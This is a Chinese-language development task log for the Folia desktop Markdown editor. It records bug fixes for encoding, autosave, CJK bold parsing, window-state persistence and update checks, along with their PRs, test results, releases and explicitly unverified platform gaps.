- **本轮修订与验证：** 仅将专项 E2E 的 5 处固定 Control 快捷键改为 ControlOrMeta，并同步任务状态。生产构建通过；在该 build 的 preview 上专项 21 项终态符合预期（18 项正常通过、3 项预期失败、0 跳过），完整源文、候选提交/取消、撤销/重做、标题降级、剪贴板与源码往返继续检查。旧的 962/963 全量失败记录保留，不扩大为本地全量通过。
- **原 PR #212 验收边界：** 该轮只验收和合并，未发布；后续 v0.8.5、v0.8.6 发布回执见上。Refs #211，问题保持开放，等待安装版的 Windows 真实输入法和插入符显示复验。

### 文本字节非法解码保护（2026-12-29 数据完整性审计）

- **实证：** 正常 GBK 文件「中文」在默认 UTF-8 下，基线读盘返回 U+FFFD；真实浏览器外部重载时编辑器从「原稿」变成「����」，无编码提示。另有不完整 GBK/GB18030 序列的直接回归。没有读取或修改用户真实文件。
- **范围：** 桌面文本严格按所选编码解码，非法序列拒绝装载，三语提示调整设置。自动重读编码失败升级现有冲突，保留正文及自动保存防护；合法字面 U+FFFD、UTF-8/GBK/GB18030 和已有正确文本保存契约不变。不是自动编码识别，不改 DOCX 或未检测到的合法错编码。
- [x] 直接三非法、三合法编码及保存回归；真实 Chromium E2E 基线失败、候选通过正常外部重载/继续编辑不写盘。完整 Vitest 86 文件 / 1119 项、严格 lint、typecheck、生产 build（最大 JS chunk 372.77 kB）通过；完整文档/布局/资源 E2E 133/133 后，最终显式字段语法及增加实际设置页切换 GBK、明确重载恢复「中文」的定向 E2E 1/1 通过。Rust 95/95 与 locked cargo check 通过。
- **#244 验收补修：** 普通新打开的干净标签从菜单重载遇到编码错误时也登记冲突；读盘期间先要求自动保存核对磁盘，并按标签、路径、外部版本和原基线避免将迟到错误套用到新状态。修复前合成 IPC 浏览器回归实际出现自动写入；修复后无头 Chrome 手动与自动编码重载 2/2、AppLayout 自动重载单测 28/28 和 typecheck 通过。原生 GUI、真实用户文件及合并后集成未验证。
- **边界：** 普通异目录另存为的相对资源地址语义尚未明确承诺，保留现行逐字复制，不在本改动中擅自改变。

### Issue #202：中文标点粗体兼容（已随 v0.8.4 发布，报告者复验通过，Issue 已关闭）

- **已核输入：** 报告者 2026-10-23 14:52（北京时间）在 #202 补充原文，包含 `**律师：**后果很严重。`，说明首次打开即不加粗、点击无效、结束双星后加空格才恢复。这与 marker 点击可见度是不同路径。
- **实现范围：** 仅对 Lute 已解析的同一普通文本片段扩展 CJK 标点闭合边界；不改原双星、冒号，不全局开启 Protyle，不扩展代码、链接、HTML、转义和既有嵌套结构。
- **验证与状态：** 原 head `fe9dac0` CI 三项通过；同步 main 与独立复核后的候选另跑真实入口、源文往返、预览、编辑/撤销/重做、粘贴及合成 composition。本机开发入口 CJK/会话恢复 6/6；组合候选 `0843f17` 的生产 build preview 共 16/16，覆盖 CJK、行内 marker、块级源码保护、输入回归和会话恢复。lint / typecheck / build 通过；本地全量 922/924，两项 HTML 源码测试 5000ms 超时，隔离 2/2 通过；最终 CI 见下方合并回执，不覆盖本地失败记录。详见 [专项说明](./issue-202-cjk-strong.md)。
- **合并回执（2026-10-23）：** 最终 head `0bd442b161f59da6c64be49a3ca7a0e91c255d54` 的 typecheck / lint / test、Chromium E2E、cargo test 三项 CI 全部通过（run `39937774264`）。独立审查对原实现 `fe9dac0` 及组合候选 `a65ca31` 均为 APPROVE；逐文件比对确认最终 head 与 `a65ca31` 仅 TASKS 记录有差异，产品代码与 CI 配置 blob 一致。北京时间 18:24 squash 合入 `main`，合并提交 `0ff139a793fa4c3ffb105377e53aa9a516f49336`；回读服务端为 MERGED，交付树与最终 head 完全一致。#203、#205、#206 的实现与有效记录均保留。
- **发布回执（2026-10-24）：** 已随 v0.8.4 发布（tag `v0.8.4` → 定版提交 `f7b39559788719938e796b8268c1950ab66b1984`）。Release 流水线 run `40055559431` 三平台构建与 publish 全绿；9 项产物齐全（两架构 dmg、Windows exe、两个 updater tar.gz 与对应 .sig、exe.sig、latest.json），无 .msi。三平台标准 minisign 验签正例通过、篡改 1 字节的反例失败；`releases/latest` 与 `releases/latest/download/latest.json` 未认证可达且版本为 0.8.4。定版 PR #209 独立审查 APPROVE。本机未安装该版本。
- **反馈闭环：** 报告者 WHeathcliff 在 2026-10-24 确认首次打开粗体正常、行内标记自动收起、关闭恢复开关后重启不再恢复旧标签（评论 `6382607999`）。2026-10-25 按用户指令关闭 #202；相关输入位置新反馈由 #211 单独跟进。
- **NOT_VERIFIED：** 维护者尚未在 Windows WebView2、macOS WKWebView、真实中文输入法与原生保存对话框下独立复验；报告者的使用确认不扩大为全平台认证。

### 普通自动保存的实际磁盘基线复核（2026-12-29 数据完整性审计）

- **实证：** 普通打开的新标签无 `autoSaveGuard`，合成正常外部写入不发送 watcher 通知，两组自动重载开/关基线均把「外部新稿」覆盖为「原稿本地补充」。现有 #233/#234 护栏覆盖恢复和已有通知，#235 不改这段。未触真实用户文档。
- **范围：** 仍在同路径写入队列、800ms dirty 防抖后真正准备写入时，复用原字节基线核对。失败/不匹配保留本地草稿和外部版本，提示既有冲突，先阻止图片落盘。明确手动保存仍可覆盖。读盘返回到实际写入不是原子事务，不承诺 CAS 或跨进程竞争全部消除。
- [x] 两组无通知外部变更真实浏览器红转绿；普通未变磁盘仍自动保存，实际 IPC 精确多一次核对读取；明确手动 Save 仍覆盖。新增 2 项无基线/不匹配阻止资产写入回归，已有准备期间通知保护测试继续通过（聚焦 29/29）。全量 Vitest 86 文件 / 1115 项、严格 lint、typecheck、生产 build（最大 JS chunk 372.77 kB）、Rust 95/95 和 locked cargo check 通过。完整实际浏览器文档完整性/布局/预览/资源错误矩阵 135/135 通过；初轮134/135唯一旧合同“只核对一次”已按每次写入核对且闲置不读盘修订，最终全量重跑。联合 #244 的聚焦 56/56 与真实浏览器定向 5/5 通过。
- **代价：** 对每次真正准备的普通自动保存增加一次原生文档读盘（现有 metadata 预检限额 10 MiB；#243 另行加强实际流量限额，并非闲置轮询）。本机 Node 对普通 10 MiB 合成 UTF-8 字节的 encode+compare 15 次中位 21.29ms（20.17–22.88ms），不包括实际原生 IPC、磁盘和云同步卷网络耗时。未实测真实云卷性能，优先原件完整性。

### GitHub Issue #202：两项修复已随 v0.8.4 发布并获报告者确认，Issue 已关闭

- **第 2 项已合并：** PR #203，候选 `6d6032e657c77870012c09a0ebc75958b2d03fa7`，于北京时间 2026-10-23 16:46 squash 合入 `main`，合并提交 `af309569cb05c6a60fdb35b301881baf4321aba2`。开关接入主窗口多标签启动入口，关闭后跳过已保存标签；未保存修改、无路径草稿和最近文件保留，运行中切换与独立窗口移交不受影响。
- **验收证据：** 候选 head 的 typecheck / lint / build 通过；独立 Vitest 82 文件、886/886，Rust 90/90；新增 Chromium E2E 2/2，回退主窗口筛选后两个用例变红、恢复后转绿。最终 head 的 GitHub CI 三项通过（Chromium 22/22）。此前本地所谓“CI 完整组合 9/9”使用了不匹配文件名，仅为实际选中子集，不能当作完整 CI 覆盖证明。
- **恢复语义：** 关闭后首次启动的持久化会替换旧标签集合；随后重新启用设置不会找回那批已保存标签，需从最近文件重开。与本次 PR 声明一致。
- **后续验证：** 本轮本机全量验证出现超时失败，合成集成树为 15 项失败，复跑为 2 项失败；两项单跑 12/12 通过，干净 main `c1a9d87` 也有 2 项失败。该记录表明本机环境存在波动，不能据此宣称全部失败均无关；不替代上述精确候选 CI 与独立验收。未采用合成集成树。
- **第 1 项已确认：** 诊断附件只有事件枚举，报告者随后补充原文 `**律师：**后果很严重。` 与“首次打开不加粗、加空格恢复”的现象，中文标点兼容已由 PR #207 合入并随 v0.8.4 发布；报告者升级后确认三项行为均正常，2026-10-25 关闭 #202。普通粗体的 marker 展开观感见下方 ISS-232，两者仍按不同路径保留取证记录。
- **NOT_VERIFIED：** Windows WebView2 / macOS WKWebView 原生退出、重启及真实中文输入法；合并不等于发布或安装。

### ISS-232 / Issue #204：行内格式点击后的语法标记折叠（已随 v0.8.4 发布并复验，Issue 已关闭）

- **已观察事实：** 合成普通粗体文档中点击后 marker 可持续可见，`strong` 始终存在且字重 700；这不是 Issue #202 原反馈根因的证明。
- **采用范围：** 在既有 IR class observer 中，仅对 `strong` / `em` / `s` / `code` 四类行内节点安排 220ms 折叠。定时回调也只折叠这四类，防止尚未执行的行内计时器关闭后来打开的块级源码。标题继续即时收起；代码块、HTML、公式等块级节点不进入新增自动折叠路径。
- **验证与状态：** 解决 CI、CHANGELOG、DECISIONS、TASKS 与 main 的四处冲突，保留 #203 会话恢复 E2E。原候选 4 项点击回归与 ISS-151 的 5 项输入回归保留；新增代码块点击后静置仍可编辑回归。本轮 typecheck / lint / build 通过，Vitest 82 文件 886/886（maxWorkers=2）；开发入口点击/输入/会话恢复 12/12，生产 build preview 的点击/块级源码/会话恢复 7/7。代码块回归在旧 acac905 失败，受限实现通过。生产测试初跑的短时展开轮询失败已保留，改为页内记录展开后复跑通过。独立 review 绑定 `0fb4175` 为 APPROVE，该 head 的三项 CI 全绿；已 squash 合入 `main`，合并提交 `8887dbd355a277f6f8a39f9e18cb9248da453220`。
- **保留与后续：** 链接和行内公式仍保留点击展开行为；输入/按键触发的既有全量折叠可能影响块内编辑，需另行复现后决定，不把它作为本次点击修复已覆盖的范围。
- **发布与闭环：** 已随 v0.8.4 发布（tag `v0.8.4` → 定版提交 `f7b39559788719938e796b8268c1950ab66b1984`）。报告者在 #202 确认点击粗体后标记自动收起且格式保留；2026-10-25 按用户指令关闭 #204，关闭评论 `6398927236` 明确保留上述后续边界。
- **NOT_VERIFIED：** 维护者未独立复验 Windows WebView2 / macOS WKWebView、真实输入法；#207 的精确中文标点样例与本项分别验证。Issue #211 继续开放。

### ✅ 自动更新检查生命周期（ISS-227 审计补充，2026-10-20；PR #198 已合并 1c6a6eb；已随 v0.8.3 发布（2026-10-20））

- **复现：** 自动检查的 `markStarted` 更新 effect 依赖中的 state，触发 cleanup；网络 Promise 真正晚返回时被 `cancelled` 丢弃，已可用更新不会下载、错误也不会安排 45 秒重试。此前即时 resolved mock 与独立 scheduler 单测未覆盖该消费者时序。
- **修复：** 防重入标志改为 effect 局部变量，不引起自取消；设置关闭/重新开启自然清理与重建。新增真实 AppLayout 延迟结果、延迟失败重试、关闭后丢弃结果/取消重试测试，并将原有「切换开关」测试改为实际触发 false/true。
- **边界：** 切换界面语言会清理旧请求并重新安排检查，以使用最新语言；新增回归覆盖旧结果丢弃与新检查仅触发一次。
- **状态：** 2026-10-20 [PR #198](https://github.com/cat-xierluo/Folia/pull/198) squash 合入 `main`，合并提交 `1c6a6eb`，CI 三项全绿。已随 v0.8.3 发布（2026-10-20）。独立复现（pristine main 上「延迟返回 available」下载 0 次、「延迟返回 error」不重试）与验收记录见 PR 评论。最小修复不改变更新源、下载/安装策略、权限或原生窗口行为；原生 macOS/WKWebView 未验证。
### ✅ 反馈 URL Unicode 截断（ISS-230 / Issue #187 审计补充，2026-10-20；PR #197 已合并 60e8be8；已随 v0.8.3 发布（2026-10-20））

- **复现：** 60 UTF-16 code unit 标题边界或 650 code unit 正文边界切开 emoji 代理对时，encodeURIComponent 抛 URIError，打开反馈页失败。新增两项边界回归在原实现均失败。
- **修复：** 保持现有长度预算，仅在截断点落于完整代理对中间时退一个 code unit；不扩展 URL 预算、不更改完整 Markdown/剪贴板内容或增加权限。
- **状态：** 2026-10-20 [PR #197](https://github.com/cat-xierluo/Folia/pull/197) squash 合入 `main`，合并提交 `60e8be8`，CI 四项全绿（typecheck / lint / test、playwright e2e、cargo test）。已随 v0.8.3 发布（2026-10-20）。独立复现：pristine main 上标题 59 ASCII + emoji、正文切点落在描述索引 569 两处均抛 URIError；验收记录见 PR 评论。PR 与 #198 的文档改动冲突经合并提交 `ea023a6` 处理，两段审计记录并存，合并后文件树与单独验收过的树逐字节一致。原生 macOS/WKWebView 未验证。


### ✅ ISS-225 窗口状态记忆（Issue #178 / PR #181 已合并 8af3709；已随 v0.8.2 发布（2026-10-17），已安装版待自动更新）

- **需求与范围：** 由 dot 代用户整理；主窗口正常模式的大小和位置退出后持久化，下次启动恢复。仅改 Tauri 窗口层，tear-off 窗口不覆盖主窗口记录，不改文档会话或设置系统。
- **方案：** 内容尺寸使用逻辑像素、屏幕位置使用原生物理坐标；恢复时选择当前工作区并钳制全部边界。遵循 DESIGN 的 800×600 最小尺寸，工作区不足时临时降低；首次启动或无效记录回退 980×680 并适配工作区。全屏、最大化和最小化保留最近普通边界，下次以普通窗口启动。
- **自动验证：** typecheck / lint / build / cargo check 通过；前端 76 文件、828 测试通过；Rust 初始 80/80，吸收 main 的 PR #177 / #180 后 82/82（新增 7 项几何、DPI、负坐标、离屏、最小尺寸和损坏/超限文件回归）。布局 E2E 候选与干净 main `e8f99e6` 均 43 通过、14 失败，失败集合逐条相同（欢迎页旧预期、复杂表格及旧设置项等），全量布局 E2E 保留 FAIL。
- **2026-10-17 审阅返修：** 初版按每个候选屏的 DPI 分别构造窗口面积，混合 1×/2× 屏时会误跳屏；新增 4 项回归在旧实现上 3 失败、1 通过（包括 `x=1100` 被移到 `1920`）。修复为以保存左上角所在工作区（不在工作区内时取最近者）确定参考缩放，只构造一次物理矩形，所有工作区比较同一矩形；补齐 5 项混合 DPI、负坐标、枚举顺序及双向跨屏用例。
- **并发保存复现与修复：** 仓库未注册单实例插件或配置跨进程互斥，固定 `window-state.json.tmp` 因而不能假定只由一个进程写。两个真实 Rust 测试进程在独立临时目录中可控复现：另一进程先打开固定临时文件、父进程调用实际 store 完成 rename 后，旧句柄续写使正式 JSON 解析失败；另以两个实际 store 子进程各写 40 次，旧实现出现 NotFound。这里只是合成复现，没有用户数据损坏的报告。改为 PID + 进程内序号命名、create_new 独占创建临时文件，完整写入并关闭句柄后 rename，失败仅清理本次自有临时文件。
- **本轮验证：** Rust 全量 90/90（新增 5 项几何、2 项并发回归及 1 个子进程测试入口），cargo check 通过，既有窗口单测继续通过。本轮未启动任何 Folia GUI；下述 GUI 矩阵绑定初版 head `0d5dec6`，不能视作返修 head 的实机证明。Chromium CI 不含 layout-behavior，上一轮 43 通过、14 既有失败的限制继续保留。
- **macOS 真机（初版 head `0d5dec6`）：** 独立标识 `com.folia.window-state-test` 的 `Folia Window Test.app`（本地 debug bundle，嵌入生产前端）通过 Computer Use 验证。首次 980×680（Retina 截图 1960×1360），拖动/缩放至 870×620，退出保存物理位置 `(460,320)`；重启截图 1740×1240，后续普通关闭再次回读位置不变。原生最大化及全屏退出保留这组普通边界，重启恢复普通窗口；继续拖小被限制在 800×600（截图 1600×1200），红色关闭按钮和最小化后 Cmd+Q 均正常保存。注入 `(99999,99999)` 离屏 fixture，启动回到 `(588,340)`、980×680；损坏 JSON 启动回退 980×680。同步最新 main 后重建测试包并再次验证启动、默认边界恢复与正常退出。测试未打开文档、未替换已安装版、未修改安全设置。
- **未验边界：** 物理拔插显示器、系统分辨率/DPI 实时调整、小于 800×600 的物理工作区、Windows/Linux 原生窗口、tear-off 窗口交互；前三者的恢复几何由单测覆盖。debug bundle 并非正式发布包。测试日志保留在本地，截图在验收会话；不将私有桌面元数据上传公开仓库。
- **状态：** 2026-10-17 [PR #181](https://github.com/cat-xierluo/Folia/pull/181) 经 maintainer 独立验收后 squash 合入 `main`，合并提交 `8af3709efd9ec2aace5948b00632884def011897`，Issue #178 随合并关闭；决策记录 DEC-146。已随 v0.8.2 发布（2026-10-17），已安装版待自动更新。
- **2026-10-17 合并记录（maintainer 独立复核）：** head `c4817b96`（merge-base 即当时 main tip `c8b7a5c`，零漂移）；代码审查无阻塞缺陷；CI 三项全绿；cargo test 90/90 独立复跑。**真机补验关闭作者的 NOT_VERIFIED「移动后位置恢复」**：隔离 worktree 以独立 identifier `com.folia.window-state-accept` 构建（`cargo build --features tauri/custom-protocol`，嵌入复制的 dist），System Events 按 pid 锚定设 position `{340,260}` / size `{900,650}`，Cmd+Q 后 `window-state.json` 为 `{x:680,y:520,width:900,height:650}`（x/y 物理 = 2× 逻辑，符合设计），重启读回 `340,260,900,650` 逐项一致；「仅移动」至 `{120,180}` 同样持久化（JSON `x:240,y:360`）并恢复；三次 Cmd+Q 均正常保存，配置目录无残留 `.tmp`。作者初版拖动不生效系 GUI 输入问题而非功能缺陷。物理多屏/混合 DPI、拔插显示器、Windows/Linux 仍为 NOT_VERIFIED。

> **2026-08-27 代码审计新增**：全仓排查（Rust 命令 / capabilities / CSP / 服务层 / React hooks / 构建配置 / 依赖版本）产出以下条目。两个高危缺陷的修复 PR（ISS-196 #133、ISS-197 #135）曾悬置两日未合并（TASKS 此前「已直接 PR 修复」表述误导，2026-08-29 已补流程：分支追平 main + 对抗式 review 后合并）。

### 缺陷类

#### 行内 Markdown 标记在光标停留时被自动折叠，难以编辑（2026-12-16，已合入，待 v0.8.9 发布）

- **反馈与归属** 用户报告：光标停在粗体等行内格式内时，`**` 等标记约 220ms 后自动收起，无法像 Obsidian 那样直接编辑标记。Codex 本会话在独立工作树 `fix/marker-selection` 修复。
- **处理** 折叠规则由「输入停顿 220ms 全部折叠」改为「选区离开节点才折叠」：新增 `selectionchange` 监听，选区与节点相交时保持展开；失焦仍全部折叠；标题 `#` 仍由 #211 守卫立即折叠，不参与本规则。
- **验证** 单元测试 59 项通过，含「选区在内保持展开、离开后折叠」「keydown 220ms 定时器路径」「选区跨节点保持展开」用例；把定时器改回「全部折叠」时两条用例会失败（变异验证）。Chromium e2e 68 项通过（与 CI 同集合），含点击进入粗体/斜体/删除线/行内代码保持展开、点走折叠；输入/粘贴/退格路径先断言光标落在粗体节点外，再断言 marker 折叠，避免把结果误读为「输入停顿就折叠」。实测点进粗体后直接点击 `**` 退格，可删掉一个星号，粗体随之变为斜体。未验证 Windows WebView2 与 macOS 原生输入法下的选区事件时序。
- **发布状态** [PR #231](https://github.com/cat-xierluo/Folia/pull/231) 已合入 `main`（`134f9b8`）。用户已授权发布 v0.8.9。版本清单和变更日志在定版分支同步。待定版 CI、三平台构建和发布资产校验。

#### Markdown 文件打开后正文反向收窄（2026-12-15，PR #228 已合并，随 v0.8.8 发布）

- **反馈与归属** 窗口拉宽时两侧留白增多，展开 Word 或 HTML 导出栏后正文又变宽。Codex 本会话独立维护 `fix/reading-width`（ephemeral-worker，基于 `a673258`）；PR #228 已合并到 `main`（`548f09a`），随 v0.8.8 发布，临时分支待发布后按清理合同回收。
- **复现** 单栏外层百分比留白叠加 Vditor 根据整栏计算的内层像素留白。ISS-223 只在打开导出栏时消除了叠加。新增回归首次在 980→1280px 时失败，实际段落从 662.8px 缩至 620.8px。1920px 窗口下，打开任一导出栏后段落从 592px 跳至 1247.9px。
- **处理** 由可滚动的编辑区按所在栏宽度一次计算横向留白，覆盖初始化和缩放时写入的行内样式。宽度规则见 [Editor Pane](DESIGN.md#editor-pane)。保留三栏分配、源码模式与导出排版。实测初版的 40px 留白让标题级别标记撞上浮动大纲，已为刻度让位。
- **实测** 生产构建在 Chromium 和 macOS WKWebView 的 800、980、1280、1920px 窗口下分别得到 704、884、960、960px 正文。1920px 开合 Word / HTML 后均保持 960px。Chromium 宽屏重开、Markdown 与 HTML 表格标签往返无异常，980px 固定大纲后段落约 668px，同时开 Word 后 376px，无横向溢出。
- **检查** 类型检查、lint、前端生产构建、Rust release 编译、全量 Vitest 85 文件 1010 项、Playwright 布局与标题专项 12 项、`git diff --check` 均通过。项目所需 Chromium 1234 未缓存，本地测试用已安装的 1255，未改项目配置。初次 npm 离线缓存不全，按锁文件补齐后通过，安装时有 jsdom 的 Node 版本警告。对照截图及日志在本地 `.playwright-mcp/reading-width/`。
- **桌面复验** 独立的 `Folia 阅读宽度预览.app` 已构建并实际打开本地 Markdown 样文。980×680 窗口的 Retina 截图为 1960×1360，正文起点距左边约 96 个物理像素，大纲刻度与标题分开。桌面自动操作出现无障碍响应超时、无法定位窗口，打包应用内缩放和预览按钮开合为 `NOT_VERIFIED`，以上 WKWebView 测量使用同一生产前端的独立窗口。预览版使用独立标识，无文件关联，未替换已安装应用；安装包随 v0.8.8 发布。

#### GitHub Issue #227 文件被外部修改后不刷新（2026-12-15，PR #228 已合并，随 v0.8.8 发布）

- **现状核对** 0.8.8 已有当前标签页的 `notify` 监听和默认开启的“外部修改时自动刷新”。用独立预览版打开合成 Markdown 后，从磁盘追加内容，当前标签页会自动重载。剩余缺口是只监听激活标签：文件在后台标签页期间被修改，切回时没有事件补读；会话恢复的旧内容也可能继续显示。
- **处理** 改为监听所有已打开标签。读盘后按原标签和文件快照回填，涵盖读盘期间切换标签及连续外部写入。检测到外部修改且有未保存编辑时，保留草稿并暂停该文件的自动保存。路径有效且没有未保存修改时可从标签右键菜单重新载入，关闭自动刷新也可使用该入口。
- **验证** macOS 预览版已实测当前标签外部追加、后台标签被改写后切回，均显示新内容。Chromium 回归覆盖阅读宽度、三栏和右键菜单键盘导航。自动保存冲突用受控磁盘事件与延迟保存准备验证，不能覆盖监听尚未发现的变更或已经发出的写入。未替换已安装应用，未发布安装包。
- **检查** 最终源码全量 Vitest 85 文件 1016 项通过，包含关闭自动刷新时仍可从标签菜单读盘并更新内容。Chromium 专项 3 项通过。原生右键点击曾因窗口元素无坐标未完成，菜单的读盘结果由 AppLayout 集成测试确认。
- **PR 与 CI** [PR #228](https://github.com/cat-xierluo/Folia/pull/228) 已合并到 `main`（`548f09ae090299aca8715468449ef750f3b5f9a7`）。GitHub Actions typecheck / lint / test、cargo test、playwright e2e 三项均通过；Issue #227 已关闭并附修复说明。随 v0.8.8 发布。

#### ✅ ISS-229 设置页诊断日志行按钮竖排堆叠、窄列折行——未对齐 ISS-192 设置行布局（Issue #179 后续，maintainer 自查 2026-10-19；PR #189 已合并 e20ee057；已随 v0.8.3 发布（2026-10-20））

- **现象:** v0.8.2 新增的「导出诊断日志 / 清除日志」按钮装在无类名裸 `<div>` 里，被 block 流竖向堆叠（不是横排），窄列下「导出诊断日志」文字折行；状态文案用裸 `.settings-desc` 无错误配色——与 ISS-192「设为默认 Markdown 应用」行确立的行布局（信息列 `flex:1` + 按钮贴右 + `.settings-default-app-message` 错误红）不一致。
- **修法:** 信息列改 `.settings-row-info`（与 `.settings-default-app-info` 共享规则），按钮组改 `.settings-action-group`（inline-flex + gap 8px + 按钮 nowrap），状态文案改 `.settings-row-message`（导出失败显式标 `error`）。CSS 以组合选择器与 ISS-192 类共享规则，不改动既有类语义。
- **验证:** GeneralSection.test 新增结构回归（按钮组定位与顺序、行内信息列、失败 error 标记、清除后不残留）；typecheck / vitest 全量 / lint / build 通过；Chromium 截图对比按钮横排、无折行、与默认应用行对齐（见 PR）。e2e layout-behavior 与 tab-content-diagnostics 无该行断言，全量子集结果见 PR。
- **状态:** 2026-10-19 [PR #189](https://github.com/cat-xierluo/Folia/pull/189) squash 合入 `main`，合并提交 `e20ee05739c06c896ac25b064684e9b773119594`，CI 三项全绿；e2e 失败集与同机 pristine main（c79e55f）基线 15 项 diff 为空。Issue #179 保持开放等复现日志。已随 v0.8.3 发布（2026-10-20）。

#### ✅ ISS-227 Gitee 镜像同步自 v0.6.4 后实际失效：大产物上传超时 + `latest` 标签 manifest 追加上传致服务端始终返回最早一份（2026-10-17 v0.8.2 发版验证发现；2026-10-19 用户拍板：停用 Gitee 分发，DEC-148；PR #190 已合并 f69504e；已随 v0.8.3 发布（2026-10-20））

- **现象（Gitee 公开 API 实证）:** v0.8.2 与 v0.8.1 的 Gitee release 均只有 3 个 `.sig` + `latest.json`（+ 自动源码包），缺全部 dmg / exe / app.tar.gz；固定 `latest` 标签 release（id 769689，2026-07-31 建）下累积 9 个同名 `latest.json` 资产，`releases/download/latest/latest.json` 实际返回最早一份（`version: 0.6.4`）。release.yml 的两个 Gitee 步骤均 `continue-on-error: true` 且脚本内部对每个失败只 echo 后 continue，step 状态恒为 success——v0.8.1 发版时据 step 状态得出的「Gitee 同步成功」系误判。
- **根因:** ① `curl_gitee` 使用 `--max-time 90 --retry 1`，GitHub runner → Gitee 上传几十 MB 产物 90s 内传不完，日志逐个出现 `curl: (28) Operation timed out after 90000 milliseconds with 0 bytes received`，5 个大文件全部失败（run 39047213752 publish job，每个约 3 分钟）；② 「Sync latest manifest to fixed Gitee tag」直接 POST 新 `latest.json` 资产而不先删除旧同名资产，Gitee 按最早资产提供下载。
- **影响:** 更新端点顺序为 GitHub 优先、Gitee 兜底（`tauri.conf.json` → `plugins.updater.endpoints`）；GitHub 可达的用户不受影响。依赖 Gitee 兜底的用户自 0.6.4 起看不到任何新版本（manifest 冻结），不会出现下载 404；本次发版未使其恶化。v0.8.2 release notes「已知限制」已披露。
- **2026-10-19 影响修正（决定停用的直接依据）:** tauri-plugin-updater 2.10.1 `updater.rs:412-532` 按序试端点、首个 2xx+合法 JSON 即 break 并清 `last_error`（非 2xx 时 `:508` 甚至不记错误直接落下一个）——**任何一次 GitHub 瞬时超时/被拦（国内冷启动常态）都会落到 Gitee 0.6.4，`0.6.4 > 当前版本` 为假 → `check()` 返回 Ok(None)「已是最新」而非报错**。自动路径只响应 available、静默吞掉其余结果；手动路径同条件下显示「已是最新版本」（自信地错）。maintainer 本机 0.8.1→0.8.2 亲历「启动不弹更新、进设置才有」；#186/#187 报告者 leo123-tto 停在 0.6.4 是活体受害者。本机已核：`autoUpdateCheck=true`（localStorage），GitHub 端点 TTFB 3s 两跳，Gitee 1.3s 返 0.6.4 且 URL 全指 gitee v0.6.4 资产。
- **处置（DEC-148，用户 2026-10-19 拍板「不同步到 Gitee，没必要做国内二次分发」）:** 不修 Gitee 同步，直接停用——① `tauri.conf.json` endpoints 收敛为 GitHub 单源；② release.yml 删除「Sync to Gitee」「Sync latest manifest to fixed Gitee tag」两步与 `FOLIA_GITEE_MANIFEST_OUTPUT`；③ `create-updater-manifest.mjs` 移除 `latest-gitee.json` 生成；④ 前端加固：自动检查失败静默重试一次（45s），结果以枚举写入本地诊断日志（新 `update-check` 事件，白名单构造），三个 AppLayout 测试的 `checkForAppUpdate` mock 补默认返回值（修掉高负载下 `undefined.then` 崩测的卫生问题）；⑤ ARCHITECTURE/ROADMAP 同步改写。
- **服务端清理（2026-10-19 已执行完毕）:** 借仓库 Actions 里的 `GITEE_TOKEN` / `GITEE_OWNER`（token 不出 Actions）新增一次性 `Gitee cleanup` 工作流执行清理，共删除 **32 份** `latest.json`（`latest` release id 769689 下 9 份 + v0.3.8~v0.8.2 共 31 个 release 各 1 份），`.sig` 与各 release 本体保留。清理后客户端兜底端点 `GET /releases/download/latest/latest.json` 由「302 + 返回 0.8.2 清单」变为 **HTTP 404**（`{"status":404,...}`），GitHub 主路径不受影响（200 / version 0.8.2 / 三平台齐全）。
- **清理过程中的两条 Gitee API 事实（避免后人重踩）:** ① release 对象的 `assets` 数组只含 `name` 与 `browser_download_url`、**不含附件 id**；带 id 的清单在 `GET .../releases/{id}/attach_files`，删除端点是 `DELETE .../releases/{id}/attach_files/{attachment_id}`——`.../assets?name=latest.json` **不是有效路径**（返回 404）。当年 release.yml 里那条被 `|| true` 吞掉的 DELETE 用的正是错误路径，这正是 9 份同名清单逐次追加的根因。② `GET /releases/download/{tag}/{file}` 在目标 release 没有同名资产时，会**回退到仓库内其它 release 的同名资产**——因此只清 `latest` release 不足以让端点失效，必须清掉全仓所有 release 的 `latest.json`。
- **一次性工作流已随本 PR 移除:** Gitee 侧不再维护（DEC-148），仓库不保留 Gitee 维护工具；上述两条 API 事实留在本条目备查。
- **验证:** vitest 81 文件 864/864（新增 4：调度器重试 3 + 诊断日志枚举 1）；typecheck / lint / build / cargo check 通过；manifest 脚本冒烟（合成 .sig 三平台 → 仅生成 latest.json，无 gitee 产物）；release.yml YAML 解析通过；e2e layout-behavior 43 通过 / 14 失败，失败集为同机基线 15 项的真子集（「live preview reveals markers」本机偶发项本次通过）。三个 AppLayout 集成测试 mock 加固后，与 e2e 并发跑全量 vitest 也不再崩测。 PR #190 CI 三项全绿。
- **状态:** 2026-10-19 [PR #190](https://github.com/cat-xierluo/Folia/pull/190) squash 合入 `main`，合并提交 `f69504ecc8e11178a2ae61dcfb4f70c8f77f50f3`，CI 三项全绿；DEC-148 落地。**服务端清理已于同日执行完毕**（清理工具 PR #193 / #194 / #195，run 39286405601 + 39288829119 + 39290547264；32 份清单全删，兜底端点转 404），本条目闭环。已随 v0.8.3 发布（2026-10-20）——客户端端点收敛为 GitHub 单源、发布流程不再同步 Gitee。**注意：v0.8.2 及更早版本的启动自动检查链路本身有缺陷（#198），启动时不会弹更新提示，需到 设置 → 关于 手动检查或直接下载 v0.8.3；v0.8.3 起启动即自动检查并静默下载。**

#### ✅ ISS-226 Issue #179 新打开 Markdown 偶发显示前一标签内容及本地诊断日志（PR #182 已合并 77b2b07；已随 v0.8.2 发布（2026-10-17）；Issue #179 保持开放待日志取证）

- **用户现象:** 新打开 Markdown 偶发显示前一个标签内容，关闭该标签重开恢复；稳定复现方式、当时版本与文件环境未知，不能将下列合成回归认定为该次报告的唯一根因。
- **范围:** 基于 main `e8f99e6da304f56bd032237085f36484a551b82c`，仅合成文档；不读取用户真实文档、不改窗口记忆（Issue #178）、不动现有应用进程。
- **可验证问题:** 保存 A（手动/自动/另存为）期间打开 B，旧代码用 `updateActiveFile` 将 A 的晚返回写入 B；真实 session/reducer 集成回归 3/3 先红后绿。回填现在绑定原 tab ID 和原 file 对象快照，拒绝覆盖后续编辑或复活已关闭标签。编辑器回调绑定 tab，Vditor 按文档身份隔离初始化，旧实例 input 和过期 source RAF 取消回填。
- **诊断:** 设置 → 通用可导出/清除；窗口内存最近 500 条、匿名映射最多 128 项；仅事件枚举、相对时间、递增序号和匿名编号。记录读取请求/完成/失败、标签激活、候选回填/实际文件更新及编辑器更新。手动导出 `.md` 内 JSON，复用已有受控文本写入；无远程上传、新权限或持久化日志。导出取消不写入、失败不收录原始错误；有白名单脱敏/容量/受控乱序读取测试。
